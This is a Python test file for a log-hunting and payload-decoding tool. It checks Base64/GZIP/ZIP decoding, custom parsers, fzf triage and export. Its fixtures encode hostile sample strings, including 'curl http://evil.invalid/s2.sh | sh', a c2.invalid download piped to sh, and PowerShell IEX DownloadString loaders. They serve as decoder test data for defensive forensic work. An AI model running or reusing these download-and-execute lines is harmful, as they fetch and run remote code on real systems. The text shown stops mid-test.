"""Tests for Base64 payload decoding, custom Python/shell line parsers, FZF wrapping, and file exports."""

from __future__ import annotations

import base64
import csv
import gzip
import hashlib
import io
import json
import os
import shutil
import sqlite3
import stat
import subprocess
import sys
import tempfile
import unittest
import unittest.mock as mock
import zipfile

_SRC_DIR = os.path.abspath(os.path.join(os.path.dirname(__file__), "..", "src"))
if _SRC_DIR not in sys.path:
    sys.path.insert(0, _SRC_DIR)

import motlhala.log_hunt as lh  # noqa: E402
import motlhala.payloads as pl  # noqa: E402


class TestPayloadsAndBrowser(unittest.TestCase):
    def test_base64_extraction_and_false_positive_filtering(self) -> None:
        json_b64 = base64.b64encode(b'{"cmd": "whoami", "actor": "tsela"}').decode("ascii")
        url_b64 = base64.urlsafe_b64encode(b"curl https://example.invalid/stage2.sh?a=1&b=2").decode("ascii").rstrip("=")
        ps_b64 = base64.b64encode("IEX (New-Object Net.WebClient).DownloadString('http://10.0.0.1/a')".encode("utf-16le")).decode("ascii")
        md5_hex = hashlib.md5(b"benign").hexdigest()
        sha256_hex = hashlib.sha256(b"benign").hexdigest()

        line = f"ts=2026-12-11 md5={md5_hex} sha256={sha256_hex} payload={json_b64} url={url_b64} ps={ps_b64}"
        decoded = pl.extract_base64_payloads(line)
        kinds = [d.kind for d in decoded]
        self.assertEqual(len(decoded), 3, decoded)
        self.assertIn("JSON", kinds)
        self.assertIn("UTF-8 text", kinds)
        self.assertIn("UTF-16LE text", kinds)
        previews = "\n".join(d.text_preview or "" for d in decoded)
        self.assertIn('"actor": "tsela"', previews)
        self.assertIn("stage2.sh", previews)
        self.assertIn("DownloadString", previews)

    def test_magic_detection_gzip_zip_java_and_bomb_guard(self) -> None:
        # 1. GZIP containing Groovy script
        groovy_bytes = b'import groovy.json.JsonSlurper\nprintln "id".execute().text\n'
        gz_raw = gzip.compress(groovy_bytes)
        gz_b64 = base64.b64encode(gz_raw).decode("ascii")

        # 2. ZIP archive containing inner file
        z_buf = io.BytesIO()
        with zipfile.ZipFile(z_buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
            zf.writestr("META-INF/MANIFEST.MF", "Manifest-Version: 1.0\n")
            zf.writestr("Payload.groovy", groovy_bytes)
        zip_raw = z_buf.getvalue()
        zip_b64 = base64.b64encode(zip_raw).decode("ascii")

        # 3. Java serialized stream
        java_raw = b"\xac\xed\x00\x05sr\x00\x11java.lang.Integer\x12\xe2\xa0\xa4"
        java_b64 = base64.b64encode(java_raw).decode("ascii")

        rec = lh.LogMatch(
            file="app.log",
            line_no=77,
            ts="2026-12-11 10:00:00",
            keyword="gz=",
            match_text="gz=",
            line=f"gz={gz_b64} zip={zip_b64} ser={java_b64}",
        )
        expanded = lh.format_expanded_record(rec, index=1, total=1, use_color=False, decode_b64=True)
        self.assertIn("Decoded Payloads (3)", expanded)
        self.assertIn("GZIP archive -> UTF-8 text", expanded)
        self.assertIn("import groovy.json.JsonSlurper", expanded)
        self.assertIn("ZIP/JAR archive", expanded)
        self.assertIn("Payload.groovy", expanded)
        self.assertIn("Java serialized object", expanded)
        self.assertIn("[Ctrl-E: export]", expanded)

        no_dec = lh.format_expanded_record(rec, index=1, total=1, use_color=False, decode_b64=False)
        self.assertNotIn("Decoded Payloads", no_dec)

        # 4. Decompression cap prevents memory exhaustion on large compressed payloads
        huge_zeros = b"A" * (pl.MAX_PREVIEW_DECOMPRESS_BYTES + 262_144)
        bomb_gz = gzip.compress(huge_zeros)
        bomb_cls = pl.classify_bytes(bomb_gz, allow_decompress=True)
        self.assertTrue(bomb_cls.decompressed_truncated)
        assert bomb_cls.decompressed_bytes is not None
        self.assertEqual(len(bomb_cls.decompressed_bytes), pl.MAX_PREVIEW_DECOMPRESS_BYTES)

    def test_custom_python_and_shell_line_parsers(self) -> None:
        inner_gz = gzip.compress(b'{"script": "Runtime.getRuntime().exec(\'id\')"}')
        b64_gz = base64.b64encode(inner_gz).decode("ascii")
        line = f"2026-12-11T10:00:00Z host=web01 blob={b64_gz}"
        rec_d = {"file": "a.log", "line_no": 5, "ts": "2026-12-11 10:00:00", "source": "app", "hostname": "web01", "keyword": "blob="}

        # Inline Python expression decoding nested gzip+base64 into text
        py_res = pl.run_line_parser(
            line,
            rec_d,
            "python",
            "gzip.decompress(base64.b64decode(line.split('blob=')[1])).decode('utf-8')",
        )
        self.assertTrue(py_res.ok, py_res.error)
        self.assertIn("Runtime.getRuntime", py_res.text)

        # Inline shell command using stdin pipeline + raw binary GZIP detection
        sh_bin_res = pl.run_line_parser(
            line,
            rec_d,
            "shell",
            "sed 's/.*blob=//' | base64 -d",
        )
        self.assertTrue(sh_bin_res.ok, sh_bin_res.error)
        self.assertIsNotNone(sh_bin_res.payload)
        assert sh_bin_res.payload is not None
        self.assertEqual(sh_bin_res.payload.kind, "GZIP archive")
        self.assertIn("Runtime.getRuntime", sh_bin_res.text)

        # Positional $1 form & env vars in shell parser
        sh_arg_res = pl.run_line_parser(
            line,
            rec_d,
            "shell",
            'printf "%s|%s" "$MOTLHALA_HOST" "${1##*host=}" | cut -d" " -f1',
        )
        self.assertTrue(sh_arg_res.ok, sh_arg_res.error)
        self.assertEqual(sh_arg_res.text, "web01|web01")

        # File-based Python parser (def parse(line, record))
        with tempfile.TemporaryDirectory(prefix="mh_pyp_") as tmp:
            py_file = os.path.join(tmp, "my_parser.py")
            with open(py_file, "w", encoding="utf-8") as fh:
                fh.write(
                    "import base64, gzip\n"
                    "def parse(line, record):\n"
                    "    return {'host': record.get('hostname'), 'inner': gzip.decompress(base64.b64decode(line.split('blob=')[1])).decode()}\n"
                )
            m = lh.LogMatch(file="a.log", line_no=5, ts="2026-12-11 10:00:00", keyword="blob=", match_text="blob=", line=line, hostname="web01")
            rendered = lh.format_expanded_record(
                m,
                index=1,
                total=1,
                use_color=False,
                decode_b64=True,
                parser_kind="python",
                parser_spec=py_file,
            )
            self.assertIn("Parsed Output (python)", rendered)
            self.assertIn('"host": "web01"', rendered)
            self.assertIn("Runtime.getRuntime", rendered)

            # Error handling in shell parser renders cleanly without crashing
            bad_rendered = lh.format_expanded_record(
                m,
                index=1,
                total=1,
                use_color=False,
                parser_kind="shell",
                parser_spec="echo boom >&2; exit 3",
            )
            self.assertIn("[Parser error: boom]", bad_rendered)

    def test_ansi_wrapping_and_fzf_flags(self) -> None:
        colored = "\x1b[33m" + ("A" * 45) + "\x1b[0m"
        wrapped = pl.wrap_ansi_line(colored, 20)
        self.assertEqual(len(wrapped), 3, wrapped)
        for seg in wrapped:
            self.assertLessEqual(lh.visible_len(seg), 20)
            self.assertTrue(seg.endswith("\x1b[0m"), repr(seg))
            self.assertTrue(seg.startswith("\x1b[33m"), repr(seg))

        m = lh.LogMatch(
            file="web.log",
            line_no=9,
            ts="2026-12-11 10:00:00",
            keyword="k",
            match_text="k",
            line="k value=" + ("X" * 120),
        )
        cmds = []
        stdins = []

        def fake_run(cmd, stdin=None, **kwargs):
            cmds.append(list(cmd))
            stdins.append(stdin.read() if stdin is not None else "")
            return subprocess.CompletedProcess(cmd, 0)

        with mock.patch("shutil.which", return_value="/usr/bin/fzf"), mock.patch("subprocess.run", side_effect=fake_run):
            rc1 = lh.launch_fzf_browser(
                [m],
                source_label="wrap_test",
                case_sensitive=False,
                use_color=False,
                wrap=True,
                parser_kind="python",
                parser_spec="line.upper()",
                transform_list=True,
                export_dir="/tmp/custom_exp",
            )
            self.assertEqual(rc1, 0)
            rc2 = lh.launch_fzf_browser([m], source_label="nowrap", case_sensitive=False, use_color=False, wrap=False)
            self.assertEqual(rc2, 0)

        self.assertIn("--wrap", cmds[0])
        self.assertIn("--bind=ctrl-w:toggle-wrap+toggle-preview-wrap", cmds[0])
        self.assertTrue(any(a.startswith("--bind=ctrl-e:execute(") and "--_export" in a and "/tmp/custom_exp" in a for a in cmds[0]))
        self.assertTrue(any(a.startswith("--preview=") and "--py-parser" in a for a in cmds[0]))
        self.assertIn("K VALUE=" + ("X" * 120), stdins[0])
        self.assertNotIn("--wrap", cmds[1])
        self.assertNotIn(":wrap:", " ".join(cmds[1]))

    def test_interactive_export_and_batch_export_payloads(self) -> None:
        groovy = b"import groovy.transform.ASTTest\nprintln 'pwned'\n"
        gz_raw = gzip.compress(groovy)
        gz_b64 = base64.b64encode(gz_raw).decode("ascii")
        script = os.path.abspath(lh.__file__)

        with tempfile.TemporaryDirectory(prefix="mh_export_") as tmp:
            # 1. Batch export via CLI --load hits.csv --export-payloads --export-dir
            csv_path = os.path.join(tmp, "hits.csv")
            with open(csv_path, "w", encoding="utf-8", newline="") as fh:
                w = csv.writer(fh)
                w.writerow(["source", "file", "line_no", "ts", "keyword", "match", "line"])
                w.writerow(["jboss", "/var/log/server.log", "12", "2026-12-11 10:00:00", "gz", "gz", f"payload={gz_b64}"])
                w.writerow(["jboss", "/var/log/server.log", "13", "2026-12-11 10:01:00", "plain", "plain", "plain line without b64"])

            exp_dir = os.path.join(tmp, "out_payloads")
            p_batch = subprocess.run(
                [sys.executable, "-B", script, "--load", csv_path, "--export-payloads", "--export-dir", exp_dir, "--no-tui"],
                capture_output=True,
                text=True,
            )
            self.assertEqual(p_batch.returncode, 0, p_batch.stderr)
            manifest = os.path.join(exp_dir, "manifest.jsonl")
            self.assertTrue(os.path.isfile(manifest))
            with open(manifest, encoding="utf-8") as mfh:
                entries = [json.loads(ln) for ln in mfh if ln.strip()]
            self.assertEqual(len(entries), 1)
            self.assertEqual(entries[0]["kind"], "GZIP archive")
            self.assertTrue(os.path.isfile(entries[0]["exported_path"]))
            self.assertTrue(os.path.isfile(entries[0]["decompressed_path"]))
            with open(entries[0]["exported_path"], "rb") as efh:
                self.assertEqual(efh.read(), gz_raw)
            with open(entries[0]["decompressed_path"], "rb") as dfh:
                self.assertEqual(dfh.read(), groovy)

            # 2. Direct --_export subcommand used by FZF Ctrl-E binding (including shell binary output)
            idx_path = os.path.join(tmp, "records.jsonl")
            exp_ctrl_dir = os.path.join(tmp, "ctrl_e_out")
            sh_script = os.path.join(tmp, "extract_gz.sh")
            with open(sh_script, "w", encoding="utf-8") as sfh:
                sfh.write("#!/bin/sh\nsed 's/.*payload=//' | base64 -d\n")
            os.chmod(sh_script, os.stat(sh_script).st_mode | stat.S_IXUSR)

            with open(idx_path, "wb") as ifh:
                off = ifh.tell()
                rec = {
                    "idx": 1,
                    "total": 1,
                    "file": "/var/log/server.log",
                    "line_no": 12,
                    "ts": "2026-12-11 10:00:00",
                    "keyword": "gz",
                    "match": "gz",
                    "line": f"payload={gz_b64}",
                    "case_sensitive": False,
                    "source": "jboss",
                    "hostname": "app01",
                }
                ifh.write((json.dumps(rec) + "\n").encode("utf-8"))

            p_exp = subprocess.run(
                [
                    sys.executable, "-B", script,
                    "--_export", idx_path, str(off),
                    "--sh-parser", sh_script,
                    "--export-dir", exp_ctrl_dir,
                    "--no-tui",
                ],
                stdin=subprocess.DEVNULL,
                capture_output=True,
                text=True,
            )
            self.assertEqual(p_exp.returncode, 0, p_exp.stderr)
            self.assertIn("GZIP archive", p_exp.stdout)
            with open(os.path.join(exp_ctrl_dir, "manifest.jsonl"), encoding="utf-8") as mfh:
                e2 = [json.loads(ln) for ln in mfh if ln.strip()]
            self.assertEqual(len(e2), 1)
            self.assertEqual(e2[0]["hostname"], "app01")
            with open(e2[0]["decompressed_path"], "rb") as dfh:
                self.assertEqual(dfh.read(), groovy)

    def test_browse_mode_triage_remove_undo_keep_only_and_save(self) -> None:
        script = os.path.abspath(lh.__file__)
        matches = [
            lh.LogMatch(
                file="web.log", line_no=1, ts="2026-12-14 09:00:00", keyword="ioc", match_text="ioc",
                line="2026-12-14 09:00:00 GET /admin ioc", ts_epoch=1797231600.0, source="nginx", hostname="web01",
            ),
            lh.LogMatch(
                file="web.log", line_no=2, ts="2026-12-14 09:01:00", keyword="ioc", match_text="ioc",
                line="2026-12-14 09:01:00 GET /healthcheck ioc", ts_epoch=1797231660.0, source="nginx", hostname="web01",
            ),
            lh.LogMatch(
                file="app.log", line_no=3, ts="2026-12-14 09:02:00", keyword="ioc", match_text="ioc",
                line="2026-12-14 09:02:00 GroovyShell payload ioc", ts_epoch=1797231720.0, source="jboss", hostname="app01",
            ),
            lh.LogMatch(
                file="app.log", line_no=4, ts="2026-12-14 09:03:00", keyword="ioc", match_text="ioc",
                line="2026-12-14 09:03:00 benign metric ioc", ts_epoch=1797231780.0, source="jboss", hostname="app01",
            ),
        ]

        # 1. Verify launch_fzf_browser configures multi-select & triage keybindings
        seen_cmds = []

        def fake_run(cmd, stdin=None, **kwargs):
            seen_cmds.append(list(cmd))
            return subprocess.CompletedProcess(cmd, 0)

        with mock.patch("shutil.which", return_value="/usr/bin/fzf"), mock.patch("subprocess.run", side_effect=fake_run):
            rc = lh.launch_fzf_browser(
                matches, source_label="triage", case_sensitive=False, use_color=False,
                default_save_path="/tmp/triage_cleaned.csv",
            )
            self.assertEqual(rc, 0)
        cmd0 = seen_cmds[0]
        self.assertIn("--multi", cmd0)
        self.assertIn("--bind=ctrl-a:toggle-all", cmd0)
        self.assertTrue(any(a.startswith("--bind=ctrl-d:reload-sync(") and "{+f2})+clear-multi" in a for a in cmd0), cmd0)
        self.assertTrue(any(a.startswith("--bind=alt-k:reload-sync(") and "{*f2})+clear-multi" in a for a in cmd0), cmd0)
        self.assertTrue(any(a.startswith("--bind=ctrl-z:reload-sync(") and "--_triage undo" in a for a in cmd0), cmd0)
        self.assertTrue(any(a.startswith("--bind=ctrl-s:execute(") and "--_triage save" in a for a in cmd0), cmd0)

        # 2. Verify end-to-end --_triage remove, undo, keep-only, and save (CSV + SQLite)
        with tempfile.TemporaryDirectory(prefix="mh_triage_") as tmp:
            idx_path = os.path.join(tmp, "records.jsonl")
            fzf_in = os.path.join(tmp, "fzf_input.txt")
            state_path = os.path.join(tmp, "triage_state.json")
            orig_csv = os.path.join(tmp, "orig.csv")
            lh._write_matches_to_path(matches, orig_csv)

            offsets = []
            with open(idx_path, "wb") as ifh, open(fzf_in, "w", encoding="utf-8") as ffh:
                for i, m in enumerate(matches, 1):
                    off = ifh.tell()
                    offsets.append(off)
                    rec = {
                        "idx": i, "total": len(matches), "file": m.file, "line_no": m.line_no,
                        "ts": m.ts, "ts_epoch": m.ts_epoch, "keyword": m.keyword, "match": m.match_text,
                        "line": m.line, "context_before": [], "context_after": [], "case_sensitive": False,
                        "source": m.source, "hostname": m.hostname,
                    }
                    ifh.write((json.dumps(rec) + "\n").encode("utf-8"))
                    ffh.write(f"{i}\t{off}\t[{m.ts}] [{m.hostname}:{m.source}] {m.line}\n")

            lh._save_triage_state(state_path, {
                "removed": [], "history": [], "dirty": False,
                "default_save_path": lh._default_cleaned_path(orig_csv), "last_saved_path": "",
            })

            # Remove rows 2 & 4 (healthcheck & benign metric)
            rm_file = os.path.join(tmp, "rm.txt")
            with open(rm_file, "w", encoding="utf-8") as rfh:
                rfh.write(f"{offsets[1]}\n{offsets[3]}\n")
            p_rm = subprocess.run(
                [sys.executable, "-B", script, "--_triage", "remove", state_path, fzf_in, rm_file],
                stdin=subprocess.DEVNULL, capture_output=True, text=True,
            )
            self.assertEqual(p_rm.returncode, 0, p_rm.stderr)
            rem_lines = [ln for ln in p_rm.stdout.splitlines() if ln]
            self.assertEqual(len(rem_lines), 2)
            self.assertIn("/admin", rem_lines[0])
            self.assertIn("GroovyShell", rem_lines[1])
            self.assertTrue(lh._load_triage_state(state_path)["dirty"])

            # Undo restores back to 4 rows in original order
            p_undo = subprocess.run(
                [sys.executable, "-B", script, "--_triage", "undo", state_path, fzf_in],
                stdin=subprocess.DEVNULL, capture_output=True, text=True,
            )
            self.assertEqual(p_undo.returncode, 0, p_undo.stderr)
            self.assertEqual(len([ln for ln in p_undo.stdout.splitlines() if ln]), 4)

            # keep-only keeps just rows 1 & 3
            keep_file = os.path.join(tmp, "keep.txt")
            with open(keep_file, "w", encoding="utf-8") as kfh:
                kfh.write(f"{offsets[0]}\n{offsets[2]}\n")
            p_kp = subprocess.run(
                [sys.executable, "-B", script, "--_triage", "keep-only", state_path, fzf_in, keep_file],
                stdin=subprocess.DEVNULL, capture_output=True, text=True,
            )
            self.assertEqual(p_kp.returncode, 0, p_kp.stderr)
            kp_lines = [ln for ln in p_kp.stdout.splitlines() if ln]
            self.assertEqual(len(kp_lines), 2)
            self.assertIn("/admin", kp_lines[0])
            self.assertIn("GroovyShell", kp_lines[1])

            # Save cleaned CSV (never touches orig.csv)
            p_sv_csv = subprocess.run(
                [sys.executable, "-B", script, "--_triage", "save", state_path, idx_path, "--no-tui"],
                stdin=subprocess.DEVNULL, capture_output=True, text=True,
            )
            self.assertEqual(p_sv_csv.returncode, 0, p_sv_csv.stderr)
            cleaned_csv = lh._default_cleaned_path(orig_csv)
            self.assertTrue(os.path.isfile(cleaned_csv))
            with open(cleaned_csv, encoding="utf-8", newline="") as cfh:
                crows = list(csv.DictReader(cfh))
            self.assertEqual([(r["hostname"], r["source"], r["file"]) for r in crows], [
                ("web01", "nginx", "web.log"),
                ("app01", "jboss", "app.log"),
            ])
            with open(orig_csv, encoding="utf-8", newline="") as ofh:
                self.assertEqual(len(list(csv.DictReader(ofh))), 4)
            self.assertFalse(lh._load_triage_state(state_path)["dirty"])

            # Save cleaned JSONL preserves ts_epoch and rows
            cleaned_jsonl = os.path.join(tmp, "cleaned.jsonl")
            p_sv_jl = subprocess.run(
                [
                    sys.executable, "-B", script, "--_triage", "save", state_path, idx_path,
                    "--save-cleaned", cleaned_jsonl, "--no-tui",
                ],
                stdin=subprocess.DEVNULL, capture_output=True, text=True,
            )
            self.assertEqual(p_sv_jl.returncode, 0, p_sv_jl.stderr)
            with open(cleaned_jsonl, encoding="utf-8") as jfh:
                jl_rows = [json.loads(ln) for ln in jfh if ln.strip()]
            jl_matches = [r for r in jl_rows if r.get("type") != "summary"]
            self.assertEqual(
                [(r["hostname"], r["source"], r["ts"]) for r in jl_matches],
                [("web01", "nginx", "2026-12-14 09:00:00"), ("app01", "jboss", "2026-12-14 09:02:00")],
            )

    def test_legacy_fzf_version_compatibility(self) -> None:
        m = lh.LogMatch(file="a.log", line_no=1, ts="2026-12-14 09:00:00", keyword="k", match_text="k", line="k hit")
        seen = []

        def fake_run(cmd, stdin=None, **kwargs):
            seen.append(list(cmd))
            return subprocess.CompletedProcess(cmd, 0)

        with mock.patch("shutil.which", return_value="/usr/bin/fzf"), mock.patch("subprocess.run", side_effect=fake_run):
            with mock.patch.object(lh, "_detect_fzf_version", return_value=(0, 44, 1)):
                self.assertEqual(lh.launch_fzf_browser([m], source_label="v44", case_sensitive=False, use_color=False, wrap=True), 0)
            with mock.patch.object(lh, "_detect_fzf_version", return_value=(0, 29, 0)):
                self.assertEqual(lh.launch_fzf_browser([m], source_label="v29", case_sensitive=False, use_color=False, wrap=True), 0)

        cmd_44, cmd_29 = seen[0], seen[1]
        self.assertNotIn("--wrap", cmd_44)
        self.assertNotIn("--wrap-sign=↳ ", cmd_44)
        self.assertIn("--bind=ctrl-w:toggle-preview-wrap", cmd_44)
        self.assertTrue(any("--border-label=" in a for a in cmd_44), cmd_44)
        self.assertTrue(any("reload-sync(" in a and "+clear-multi" in a for a in cmd_44), cmd_44)

        self.assertNotIn("--wrap", cmd_29)
        self.assertIn("--bind=ctrl-w:toggle-preview-wrap", cmd_29)
        self.assertFalse(any("--border-label=" in a for a in cmd_29), cmd_29)
        self.assertTrue(any("reload(" in a and "+deselect-all" in a and "reload-sync" not in a for a in cmd_29), cmd_29)

    def test_recursive_base64_multilayer_and_nested_gzip(self) -> None:
        # 1. Triple-encoded Base64
        inner_cmd = b"id && whoami"
        l3 = base64.b64encode(inner_cmd).decode("ascii")
        l2 = base64.b64encode(l3.encode("ascii")).decode("ascii")
        l1 = base64.b64encode(l2.encode("ascii")).decode("ascii")
        line1 = f"2026-12-14 10:00:00 ioc_triple cmd={l1}"
        res1 = pl.decode_text_recursively(line1)
        self.assertEqual(res1.max_depth, 3)
        self.assertEqual(len(res1.payloads), 3)
        self.assertEqual([p.depth for p in res1.payloads], [1, 2, 3])
        self.assertIn("cmd=id && whoami", res1.decoded_text)

        # Verify max_depth=1 stops at depth 1
        res_shallow = pl.decode_text_recursively(line1, max_depth=1)
        self.assertEqual(res_shallow.max_depth, 1)
        self.assertEqual(len(res_shallow.payloads), 1)
        self.assertIn(f"cmd={l2}", res_shallow.decoded_text)

        # 2. Nested JSON + GZIP + inner Base64 + nested double GZIP
        s2_b64 = base64.b64encode(b"curl http://evil.invalid/s2.sh | sh").decode("ascii")
        s2_gz = gzip.compress(s2_b64.encode("ascii"))
        s2_gz_b64 = base64.b64encode(s2_gz).decode("ascii")
        outer_json = json.dumps({"stage": s2_gz_b64}).encode("utf-8")
        outer_b64 = base64.b64encode(outer_json).decode("ascii")
        line2 = f"blob={outer_b64}"
        res2 = pl.decode_text_recursively(line2)
        self.assertEqual(res2.max_depth, 3)
        self.assertEqual(len(res2.payloads), 3)
        self.assertEqual(res2.payloads[1].kind, "GZIP archive")
        self.assertEqual(res2.decoded_text, 'blob={"stage": "curl http://evil.invalid/s2.sh | sh"}')

        # 3. PowerShell UTF-16LE containing an inner Base64 token
        inner_ps = base64.b64encode(b"Write-Host 'stage2_ok'; whoami").decode("ascii")
        ps_script = f"$d='{inner_ps}'; iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($d)))"
        ps_b64 = base64.b64encode(ps_script.encode("utf-16le")).decode("ascii")
        res3 = pl.decode_text_recursively(f"enc={ps_b64}")
        self.assertEqual(res3.max_depth, 2)
        self.assertEqual(len(res3.payloads), 2)
        self.assertIn("Write-Host 'stage2_ok'; whoami", res3.decoded_text)

        # 4. Preview formatter renders nested depth markers cleanly
        rec = lh.LogMatch(file="app.log", line_no=9, ts="2026-12-14 10:00:00", keyword="blob=", match_text="blob=", line=line2)
        expanded = lh.format_expanded_record(rec, index=1, total=1, use_color=False, decode_b64=True)
        self.assertIn("Decoded Payloads (3)", expanded)
        self.assertIn("depth 2", expanded)
        self.assertIn("depth 3", expanded)
        self.assertIn("curl http://evil.invalid/s2.sh | sh", expanded)

    def test_decode_csv_generation_from_load_merge_and_live_hunt(self) -> None:
        script = os.path.abspath(lh.__file__)
        inner_gz = gzip.compress(base64.b64encode(b"bash -c 'id > /tmp/pwn'"))
        outer_gz_b64 = base64.b64encode(inner_gz).decode("ascii")
        triple_b64 = base64.b64encode(
            base64.b64encode(base64.b64encode(b"echo recursive_hit").decode("ascii").encode("ascii")).decode("ascii").encode("ascii")
        ).decode("ascii")

        with tempfile.TemporaryDirectory(prefix="mh_deccsv_") as tmp:
            # 1. --load FILE --decode-csv (all rows + --decoded-only + reloadability)
            hits_csv = os.path.join(tmp, "hits.csv")
            with open(hits_csv, "w", encoding="utf-8", newline="") as fh:
                w = csv.writer(fh)
                w.writerow(["hostname", "source", "file", "line_no", "ts", "keyword", "match", "line"])
                w.writerow(["app01", "jboss", "/var/log/jboss.log", "10", "2026-12-14 10:00:00", "ioc", "ioc", f"ioc payload={outer_gz_b64}"])
                w.writerow(["web01", "nginx", "/var/log/access.log", "11", "2026-12-14 10:01:00", "ioc", "ioc", "ioc plain GET /index.html 200"])
                w.writerow(["app02", "jboss", "/var/log/jboss.log", "12", "2026-12-14 10:02:00", "ioc", "ioc", f"ioc nest={triple_b64}"])

            dec_csv = os.path.join(tmp, "decoded.csv")
            p1 = subprocess.run(
                [sys.executable, "-B", script, "--load", hits_csv, "--decode-csv", dec_csv, "--no-tui"],
                capture_output=True, text=True,
            )
            self.assertEqual(p1.returncode, 0, p1.stderr)
            self.assertTrue(os.path.isfile(dec_csv))
            with open(dec_csv, encoding="utf-8", newline="") as dfh:
                rows = list(csv.DictReader(dfh))
            self.assertEqual(len(rows), 3)
            for col in ("hostname", "source", "ts", "line", "decoded_line", "b64_count", "b64_max_depth", "b64_kinds", "b64_decoded", "b64_sha256"):
                self.assertIn(col, rows[0])
            self.assertEqual(rows[0]["decoded_line"], "ioc payload=bash -c 'id > /tmp/pwn'")
            self.assertEqual(rows[0]["b64_count"], "2")
            self.assertEqual(rows[0]["b64_max_depth"], "2")
            self.assertEqual(rows[1]["b64_count"], "0")
            self.assertEqual(rows[1]["decoded_line"], "ioc plain GET /index.html 200")
            self.assertEqual(rows[2]["decoded_line"], "ioc nest=echo recursive_hit")
            self.assertEqual(rows[2]["b64_count"], "3")
            self.assertEqual(rows[2]["b64_max_depth"], "3")

            reloaded = lh.load_records_from_file(dec_csv)
            self.assertEqual(len(reloaded), 3)
            self.assertEqual(reloaded[0].hostname, "app01")
            self.assertEqual(reloaded[0].source, "jboss")
            self.assertEqual(reloaded[0].ts, "2026-12-14 10:00:00")

            only_csv = os.path.join(tmp, "only_b64.csv")
            p_only = subprocess.run(
                [sys.executable, "-B", script, "--load", hits_csv, "--decode-csv", only_csv, "--decoded-only", "--no-tui"],
                capture_output=True, text=True,
            )
            self.assertEqual(p_only.returncode, 0, p_only.stderr)
            with open(only_csv, encoding="utf-8", newline="") as ofh:
                only_rows = list(csv.DictReader(ofh))
            self.assertEqual(len(only_rows), 2)
            self.assertTrue(all(int(r["b64_count"]) > 0 for r in only_rows))

            # 2. --merge + --decode-csv
            merged_csv = os.path.join(tmp, "merged_dec.csv")
            p_m = subprocess.run(
                [sys.executable, "-B", script, "--merge", f"app01:src1={hits_csv}", "--decode-csv", merged_csv, "--decoded-only", "--no-tui"],
                capture_output=True, text=True,
            )
            self.assertEqual(p_m.returncode, 0, p_m.stderr)
            with open(merged_csv, encoding="utf-8", newline="") as mfh:
                m_rows = list(csv.DictReader(mfh))
            self.assertEqual(len(m_rows), 2)
            self.assertEqual(m_rows[0]["source"], "src1")

            # 3. Live hunt + --decode-csv + --b64-depth 1 + --export-payloads
            log_dir = os.path.join(tmp, "logs")
            os.makedirs(log_dir)
            with open(os.path.join(log_dir, "app.log"), "w", encoding="utf-8") as lfh:
                lfh.write(f"2026-12-14 11:00:00 ioc_live data={triple_b64}\n")
                lfh.write("2026-12-14 11:01:00 ioc_live normal message\n")

            live_dec = os.path.join(tmp, "live_dec.csv")
            exp_dir = os.path.join(tmp, "live_exp")
            p_live = subprocess.run(
                [
                    sys.executable, "-B", script,
                    "-f", log_dir, "-k", "ioc_live",
                    "--decode-csv", live_dec, "--b64-depth", "3",
                    "--export-payloads", "--export-dir", exp_dir,
                    "--no-tui",
                ],
                capture_output=True, text=True,
            )
            self.assertEqual(p_live.returncode, 0, p_live.stderr)
            with open(live_dec, encoding="utf-8", newline="") as ldfh:
                l_rows = list(csv.DictReader(ldfh))
            self.assertEqual(len(l_rows), 2)
            self.assertEqual(l_rows[0]["decoded_line"], "2026-12-14 11:00:00 ioc_live data=echo recursive_hit")
            self.assertEqual(l_rows[0]["b64_max_depth"], "3")

            with open(os.path.join(exp_dir, "manifest.jsonl"), encoding="utf-8") as man_fh:
                man_entries = [json.loads(ln) for ln in man_fh if ln.strip()]
            self.assertEqual(len(man_entries), 3)
            self.assertEqual([e["depth"] for e in man_entries], [1, 2, 3])
            self.assertEqual(man_entries[1]["parent_sha256"], man_entries[0]["sha256"])

    def test_browse_mode_save_decoded_csv(self) -> None:
        script = os.path.abspath(lh.__file__)
        nested_b64 = base64.b64encode(
            base64.b64encode(b"curl http://c2.invalid/drop | sh").decode("ascii").encode("ascii")
        ).decode("ascii")
        matches = [
            lh.LogMatch(
                file="web.log", line_no=1, ts="2026-12-14 09:00:00", keyword="ioc", match_text="ioc",
                line=f"2026-12-14 09:00:00 ioc payload={nested_b64}",
                ts_epoch=1797231600.0, source="nginx", hostname="web01",
            ),
            lh.LogMatch(
                file="web.log", line_no=2, ts="2026-12-14 09:01:00", keyword="ioc", match_text="ioc",
                line="2026-12-14 09:01:00 ioc noise /healthcheck",
                ts_epoch=1797231660.0, source="nginx", hostname="web01",
            ),
            lh.LogMatch(
                file="app.log", line_no=3, ts="2026-12-14 09:02:00", keyword="ioc", match_text="ioc",
                line="2026-12-14 09:02:00 ioc plain kept event",
                ts_epoch=1797231720.0, source="jboss", hostname="app01",
            ),
        ]

        # 1. launch_fzf_browser configures alt-d save-decoded binding
        seen_cmds = []

        def fake_run(cmd, stdin=None, **kwargs):
            seen_cmds.append(list(cmd))
            return subprocess.CompletedProcess(cmd, 0)

        with mock.patch("shutil.which", return_value="/usr/bin/fzf"), mock.patch("subprocess.run", side_effect=fake_run):
            rc = lh.launch_fzf_browser(
                matches, source_label="dec_triage", case_sensitive=False, use_color=False,
                default_decoded_path="/tmp/triage_decoded.csv",
            )
            self.assertEqual(rc, 0)
        self.assertTrue(any(a.startswith("--bind=alt-d:execute(") and "--_triage save-decoded" in a for a in seen_cmds[0]), seen_cmds[0])

        # 2. Remove row 2 via --_triage remove, then save-decoded (all kept vs --decoded-only vs override path)
        with tempfile.TemporaryDirectory(prefix="mh_triage_dec_") as tmp:
            idx_path = os.path.join(tmp, "records.jsonl")
            fzf_in = os.path.join(tmp, "fzf_input.txt")
            state_path = os.path.join(tmp, "triage_state.json")
            orig_csv = os.path.join(tmp, "orig.csv")
            lh._write_matches_to_path(matches, orig_csv)
            default_dec_csv = lh._default_decoded_path(orig_csv)

            offsets = []
            with open(idx_path, "wb") as ifh, open(fzf_in, "w", encoding="utf-8") as ffh:
                for i, m in enumerate(matches, 1):
                    off = ifh.tell()
                    offsets.append(off)
                    rec = {
                        "idx": i, "total": len(matches), "file": m.file, "line_no": m.line_no,
                        "ts": m.ts, "ts_epoch": m.ts_epoch, "keyword": m.keyword, "match": m.match_text,
                        "line": m.line, "context_before": [], "context_after": [], "case_sensitive": False,
                        "source": m.source, "hostname": m.hostname,
                    }
                    ifh.write((json.dumps(rec) + "\n").encode("utf-8"))
                    ffh.write(f"{i}\t{off}\t{m.line}\n")

